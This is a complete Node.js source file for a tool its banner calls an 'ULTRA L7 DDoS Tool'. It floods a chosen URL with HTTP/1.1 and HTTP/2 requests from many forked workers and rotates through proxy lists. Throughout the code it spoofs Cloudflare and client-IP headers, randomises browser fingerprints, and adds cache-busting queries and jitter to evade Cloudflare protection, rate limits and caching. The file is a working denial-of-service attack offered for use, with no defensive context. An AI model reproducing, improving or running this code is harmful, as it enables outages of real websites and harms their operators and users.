const https = require('https');
const http = require('http');
const http2 = require('http2');
const fs = require('fs');
const crypto = require('crypto');
const cluster = require('cluster');
const os = require('os');
const { SocksProxyAgent } = require('socks-proxy-agent');
const { HttpsProxyAgent } = require('https-proxy-agent');

// ========== HIGH PERFORMANCE CONFIG ==========
process.setMaxListeners(0);
process.env.UV_THREADPOOL_SIZE = os.cpus().length * 4;

let targetUrl, timeSec, threads, rate, proxyFile;
let methods = { bypass: false, ratelimit: false, cache: false, randompath: false, http2: true };

// Parse arguments
const args = process.argv.slice(2);
if (args.includes('--all')) {
    methods.bypass = methods.ratelimit = methods.cache = methods.randompath = true;
    args.splice(args.indexOf('--all'), 1);
}
if (args.includes('--bypass')) { methods.bypass = true; args.splice(args.indexOf('--bypass'), 1); }
if (args.includes('--ratelimit')) { methods.ratelimit = true; args.splice(args.indexOf('--ratelimit'), 1); }
if (args.includes('--cache')) { methods.cache = true; args.splice(args.indexOf('--cache'), 1); }
if (args.includes('--randompath')) { methods.randompath = true; args.splice(args.indexOf('--randompath'), 1); }
if (args.includes('--no-http2')) { methods.http2 = false; args.splice(args.indexOf('--no-http2'), 1); }

[targetUrl, timeSec, threads, rate, proxyFile] = args;

if (!targetUrl || !timeSec || !threads || !rate) {
    console.log(`
\x1b[31m[Zarkkk] ULTRA L7 DDoS Tool\x1b[0m
Usage: node l7.js <url> <time> <threads> <rate> <proxy.txt> [options]

Options:
  --bypass       : Bypass Cloudflare with advanced headers
  --ratelimit    : Bypass rate limiting
  --cache        : Bypass cache with random queries
  --randompath   : Randomize paths
  --no-http2     : Disable HTTP/2 (use HTTP/1.1)
  --all          : Enable all methods

Example: node l7.js https://target.com 60 200 10000 proxies.txt --all
    `);
    process.exit(1);
}

// ========== PROXY LOADER ==========
let proxies = [];
if (proxyFile && fs.existsSync(proxyFile)) {
    proxies = fs.readFileSync(proxyFile, 'utf8').split('\n').filter(p => p.trim());
    console.log(`[+] Loaded ${proxies.length} proxies`);
}

const proxyAgentCache = new Map();
function getProxyAgent(proxy) {
    if (!proxy) return null;
    if (proxyAgentCache.has(proxy)) return proxyAgentCache.get(proxy);
    let agent;
    if (proxy.startsWith('socks4://') || proxy.startsWith('socks5://')) {
        agent = new SocksProxyAgent(proxy);
    } else {
        agent = new HttpsProxyAgent(proxy.startsWith('http') ? proxy : 'http://' + proxy);
    }
    proxyAgentCache.set(proxy, agent);
    return agent;
}

// ========== ADVANCED FINGERPRINT ==========
const userAgents = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1'
];

const acceptLangs = ['en-US,en;q=0.9', 'vi-VN,vi;q=0.8,en-US;q=0.7', 'fr-FR,fr;q=0.9', 'ja-JP,ja;q=0.8', 'de-DE,de;q=0.9'];
const secChUa = ['"Chromium";v="120", "Not?A_Brand";v="24"', '"Google Chrome";v="120", "Chromium";v="120"', '"Microsoft Edge";v="120"'];

function randomString(len) {
    return crypto.randomBytes(Math.ceil(len/2)).toString('hex').slice(0, len);
}

function randomIP() {
    return `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`;
}

function randomPath() {
    const paths = ['/', '/api', '/login', '/home', '/dashboard', '/admin', '/wp-admin', '/.env', '/config', '/backup', '/static', '/assets', '/images', '/css', '/js'];
    if (methods.randompath) {
        return '/' + randomString(8) + '/' + randomString(6) + '?t=' + Date.now() + '&r=' + randomString(4);
    }
    return paths[Math.floor(Math.random() * paths.length)] + (methods.cache ? '?_=' + Date.now() + '&' + randomString(6) + '=' + randomString(8) : '');
}

function generateHeaders(host, proxyIp, isHttp2 = false) {
    const headers = {
        'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)],
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
        'Accept-Language': acceptLangs[Math.floor(Math.random() * acceptLangs.length)],
        'Accept-Encoding': 'gzip, deflate, br',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'none',
        'Cache-Control': methods.cache ? 'no-cache, no-store, must-revalidate' : 'max-age=0',
        'Pragma': methods.cache ? 'no-cache' : ''
    };

    if (!isHttp2) {
        headers['Sec-Ch-Ua'] = secChUa[Math.floor(Math.random() * secChUa.length)];
        headers['Sec-Ch-Ua-Mobile'] = '?0';
        headers['Sec-Ch-Ua-Platform'] = '"Windows"';
    }

    if (methods.bypass) {
        headers['CF-Connecting-IP'] = randomIP();
        headers['CF-IPCountry'] = ['US','VN','JP','DE','FR','GB','SG','KR'][Math.floor(Math.random()*8)];
        headers['CF-Ray'] = randomString(16) + '-' + ['LHR','CDG','FRA','SIN','HKG','LAX'][Math.floor(Math.random()*6)];
        headers['X-Forwarded-For'] = proxyIp || randomIP();
        headers['X-Real-IP'] = randomIP();
        headers['True-Client-IP'] = randomIP();
        headers['X-Originating-IP'] = randomIP();
    }

    if (methods.ratelimit) {
        headers['X-Request-ID'] = randomString(32);
        headers['X-Requested-With'] = 'XMLHttpRequest';
        headers['X-Session-ID'] = randomString(24);
    }

    return headers;
}

// ========== CONNECTION POOL FOR HIGH RPS ==========
const connectionPool = new Map();
const agentPool = new Map();

function getAgent(host, useProxy = false, proxy = null) {
    const key = useProxy ? proxy : host;
    if (agentPool.has(key)) return agentPool.get(key);
    
    const agent = new https.Agent({
        keepAlive: true,
        keepAliveMsecs: 60000,
        maxSockets: Infinity,
        maxFreeSockets: 256,
        scheduling: 'lifo',
        timeout: 10000,
        rejectUnauthorized: false
    });
    agentPool.set(key, agent);
    return agent;
}

// ========== HTTP/2 CLIENT FOR MAX PERFORMANCE ==========
class HTTP2Client {
    constructor(host, proxy = null) {
        this.host = host;
        this.proxy = proxy;
        this.client = null;
        this.streams = 0;
        this.reconnect();
    }
    
    reconnect() {
        if (this.client && !this.client.destroyed) return;
        try {
            this.client = http2.connect(this.host, {
                rejectUnauthorized: false,
                settings: {
                    enablePush: false,
                    initialWindowSize: 65535,
                    maxConcurrentStreams: 1000
                }
            });
            this.client.on('error', () => {});
            this.client.on('goaway', () => setTimeout(() => this.reconnect(), 100));
        } catch(e) {}
    }
    
    request(headers) {
        if (!this.client || this.client.destroyed) this.reconnect();
        if (!this.client) return null;
        try {
            const req = this.client.request(headers);
            req.on('error', () => {});
            req.end();
            return req;
        } catch(e) { return null; }
    }
}

const http2Clients = new Map();

// ========== ULTRA FAST REQUEST ==========
async function sendRequestFast(target, proxy, useHttp2 = false) {
    return new Promise((resolve) => {
        const parsedUrl = new URL(target);
        const finalPath = randomPath();
        const headers = generateHeaders(parsedUrl.hostname, proxy?.split(':')[0], useHttp2);
        
        if (useHttp2 && methods.http2 && parsedUrl.protocol === 'https:') {
            const hostKey = parsedUrl.hostname;
            let client = http2Clients.get(hostKey);
            if (!client) {
                client = new HTTP2Client(target);
                http2Clients.set(hostKey, client);
            }
            headers[':method'] = 'GET';
            headers[':path'] = finalPath;
            headers[':authority'] = parsedUrl.hostname;
            headers[':scheme'] = 'https';
            delete headers['Connection'];
            
            const req = client.request(headers);
            if (req) {
                req.on('response', () => resolve({ status: 200, success: true }));
                req.on('error', () => resolve({ status: 0, success: false }));
                setTimeout(() => { if (!req.closed) req.close(); resolve({ status: 0, success: false }); }, 3000);
            } else {
                resolve({ status: 0, success: false });
            }
            return;
        }
        
        // HTTP/1.1 with connection reuse
        const agent = proxy ? getProxyAgent(proxy) : getAgent(parsedUrl.hostname);
        const options = {
            hostname: parsedUrl.hostname,
            port: parsedUrl.port || (parsedUrl.protocol === 'https:' ? 443 : 80),
            path: finalPath,
            method: Math.random() < 0.95 ? 'GET' : 'POST',
            headers: headers,
            timeout: 2000,
            agent: agent,
            rejectUnauthorized: false,
            keepAlive: true
        };

        const protocol = parsedUrl.protocol === 'https:' ? https : http;
        const req = protocol.request(options, (res) => {
            res.resume();
            resolve({ status: res.statusCode || 200, success: true });
        });

        req.on('error', () => resolve({ status: 0, success: false }));
        req.on('timeout', () => { req.destroy(); resolve({ status: 0, success: false }); });
        
        if (options.method === 'POST') {
            req.write(randomString(64));
        }
        req.end();
    });
}

// ========== WORKER PROCESS ==========
if (cluster.isPrimary) {
    console.log(`\x1b[31m[Zarkkk] LAYER 7\x1b[0m`);
    console.log(`Target: ${targetUrl}`);
    console.log(`Duration: ${timeSec}s | Threads: ${threads} | Target Rate: ${rate} req/s`);
    console.log(`HTTP/2: ${methods.http2 ? 'ENABLED' : 'DISABLED'}`);
    console.log(`Methods: Bypass=${methods.bypass} | Ratelimit=${methods.ratelimit} | Cache=${methods.cache} | RandomPath=${methods.randompath}`);
    console.log(`Proxies: ${proxies.length || 'Direct attack (no proxy)'}\n`);
    console.log(`\x1b[33m[!] Starting massive attack...\x1b[0m\n`);

    let totalReqs = 0;
    const startTime = Date.now();
    
    for (let i = 0; i < parseInt(threads); i++) {
        const worker = cluster.fork();
        worker.on('message', (msg) => {
            if (msg.type === 'stats') {
                totalReqs += msg.count;
                const elapsed = (Date.now() - startTime) / 1000;
                const currentRps = Math.round(totalReqs / elapsed);
                process.stdout.write(`\r\x1b[36m[RPS: ${currentRps}] Total: ${totalReqs} reqs\x1b[0m`);
            }
        });
    }

    setTimeout(() => {
        console.log(`\n\n\x1b[32m[+] Attack finished! Total requests: ${totalReqs}\x1b[0m`);
        console.log(`\x1b[33m[+] Average RPS: ${Math.round(totalReqs / parseInt(timeSec))}\x1b[0m`);
        process.exit(0);
    }, parseInt(timeSec) * 1000);

} else {
    // Worker - high performance loop
    const endTime = Date.now() + (parseInt(timeSec) * 1000);
    const ratePerWorker = parseInt(rate) / parseInt(threads);
    const useHttp2 = methods.http2 && targetUrl.startsWith('https');
    let requestCount = 0;
    let lastReport = Date.now();
    
    // Create batch promises for higher throughput
    async function sendBatch(batchSize) {
        const promises = [];
        for (let i = 0; i < batchSize; i++) {
            const proxy = proxies.length ? proxies[Math.floor(Math.random() * proxies.length)] : null;
            promises.push(sendRequestFast(targetUrl, proxy, useHttp2));
        }
        await Promise.all(promises);
    }
    
    async function attackLoop() {
        if (Date.now() >= endTime) {
            process.exit(0);
        }
        
        const batchSize = Math.max(1, Math.min(50, Math.floor(ratePerWorker / 20)));
        const startBatch = Date.now();
        
        await sendBatch(batchSize);
        requestCount += batchSize;
        
        // Report stats to master every second
        if (Date.now() - lastReport >= 1000) {
            process.send({ type: 'stats', count: requestCount });
            requestCount = 0;
            lastReport = Date.now();
        }
        
        // Calculate delay to maintain exact rate
        const elapsed = Date.now() - startBatch;
        const expectedDelay = (batchSize / ratePerWorker) * 1000;
        const delay = Math.max(0, expectedDelay - elapsed);
        
        setTimeout(attackLoop, delay);
    }
    
    // Jitter for ratelimit bypass
    const initialDelay = methods.ratelimit ? Math.random() * 100 : 10;
    setTimeout(attackLoop, initialDelay);
}